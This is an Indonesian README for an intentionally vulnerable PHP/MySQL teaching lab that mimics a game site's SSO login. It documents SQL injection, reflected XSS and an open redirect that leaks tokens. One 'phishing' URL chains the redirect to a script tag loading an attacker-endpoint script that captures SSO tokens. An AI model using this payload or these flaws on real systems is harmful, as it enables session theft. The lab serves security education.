# Insecure Fornait

> **⚠️ PERINGATAN:** Proyek ini **sengaja dibuat rentan** untuk kebutuhan praktikum/edukasi keamanan web.

---

## 🧩 Teknologi

- PHP (via XAMPP)
- MySQL (via XAMPP)
- HTML, CSS, JavaScript

---

## 📁 Struktur Proyek

| Path | Keterangan |
|---|---|
| `apikgames.com/fornait/index.html` | Landing page “FORNAIT” + tombol sign-in ke portal akun |
| `accounts.apikgames.com/login.html` | Halaman login (SSO entry) |
| `accounts.apikgames.com/fb_oauth.php` | Simulasi OAuth/SSO (generate token, login, redirect) |
| `accounts.apikgames.com/dashboard.php` | Dashboard setelah login |
| `it2004stats.apikgames.com.php` | Pencarian & tabel statistik pertandingan (Dummy) |
| `config.php` | Konfigurasi koneksi database |
| `db_setup.sql` | Pembuatan DB + tabel + seed data |
| `attacker/` | Simulasi “attacker endpoint” (untuk demonstrasi kebocoran token) |
| `assets/` | Asset gambar |
| `styles/` | CSS |

---

## 🛠️ Setup

### Prasyarat

- XAMPP terpasang (Apache + MySQL + PHP)

### Langkah instalasi

1. Jalankan XAMPP Control Panel, aktifkan **Apache** dan **MySQL**.

2. Pastikan folder proyek berada di web root XAMPP:
   - Windows (umum): `C:\xampp\htdocs\vulnweblab\`

3. Import database:
   - Buka phpMyAdmin: `http://localhost/phpmyadmin`
   - Tab **SQL** → jalankan isi file `db_setup.sql`

4. Cek koneksi DB di `config.php`:
   - host: `localhost`
   - user: `root`
   - password: kosong
   - database: `apikgames_db`

---

## ▶️ Cara Menjalankan

- Landing page:
  - `http://localhost/vulnweblab/apikgames.com/fornait/index.html`

- Portal akun (SSO):
  - `http://localhost/vulnweblab/accounts.apikgames.com/login.html`

- Statistik pertandingan:
  - `http://localhost/vulnweblab/it2004stats.apikgames.com.php`

- Normal Login OAuth:
  - `http://localhost/vulnweblab/accounts.apikgames.com/fb_oauth.php?redirect_url=dashboard.php?page=home`

- Phising Login OAuth:
  - `http://localhost/vulnweblab/accounts.apikgames.com/fb_oauth.php?redirect_url=http://localhost/vulnweblab/it2004stats.apikgames.com.php?match="><script src="http://localhost/vulnweblab/attacker/xss.js"></script>`

---

## 🔐 Alur Fitur

1. Buka landing page Fornait → klik **Sign In**.
2. Pilih SSO “FB” → masuk ke halaman simulasi OAuth.
3. Generate token → login → diarahkan ke dashboard.
4. Buka halaman stats → cari match untuk melihat data dari database.

---

## 🧪 Fokus Pembelajaran Keamanan

Proyek ini mengandung contoh kerentanan yang **disengaja**. Detailnya sengaja dijelaskan pada level konsep agar aman digunakan untuk pembelajaran lokal.

### 1) SQL Injection (SQLi)

- Lokasi: `it2004stats.apikgames.com.php`
- Penyebab: input `match` digabung langsung ke string query SQL.
- Dampak: query dapat dimanipulasi sehingga data terbaca/berubah di luar semestinya.

**Arah perbaikan:** gunakan *prepared statement* (contoh “VERSI AMAN” sudah tersedia sebagai komentar di file).

### 2) Reflected XSS

- Lokasi: `it2004stats.apikgames.com.php`
- Penyebab: nilai `match` dipantulkan kembali ke HTML tanpa encoding.
- Dampak: skrip tak tepercaya bisa dieksekusi di browser korban.

**Arah perbaikan:** gunakan `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` saat menampilkan input user (contoh “VERSI AMAN” juga sudah disiapkan).

### 3) Open Redirect & Token Leak

- Lokasi: `accounts.apikgames.com/fb_oauth.php`
- Penyebab: parameter `redirect_url` tidak divalidasi (tidak ada allowlist) dan token SSO ikut ditempel ke URL query.
- Dampak: token bisa bocor melalui URL (history, log, referer) atau diarahkan ke halaman tak semestinya.

**Arah perbaikan:** validasi `redirect_url` terhadap allowlist dan hindari mengirim token lewat query string (contoh “VERSI AMAN” tersedia di file).

### 4) Simulasi “Attacker Endpoint”

- Folder `attacker/` berisi endpoint sederhana untuk menyimpan token ke `hasil.txt` dan skrip JS untuk demonstrasi kebocoran token.

---

## ⚠️ Etika & Batasan

Gunakan proyek ini hanya untuk:

- Praktikum di mesin sendiri / lab terkontrol
- Memahami akar masalah dan cara mitigasi

Jangan gunakan teknik yang dipelajari di sini pada sistem yang bukan milik sendiri atau tanpa izin eksplisit.

---

## Referensi

1. https://blog.checkpoint.com/research/fortnite-vulnerability-where-only-the-secure-survive/
2. https://research.checkpoint.com/2019/hacking-fortnite/
3. https://medium.com/@sashni/dont-play-games-with-your-cybersecurity-c3dbea71685b
4. https://www.classaction.org/media/heidbreder-v-epic-games-inc.pdf
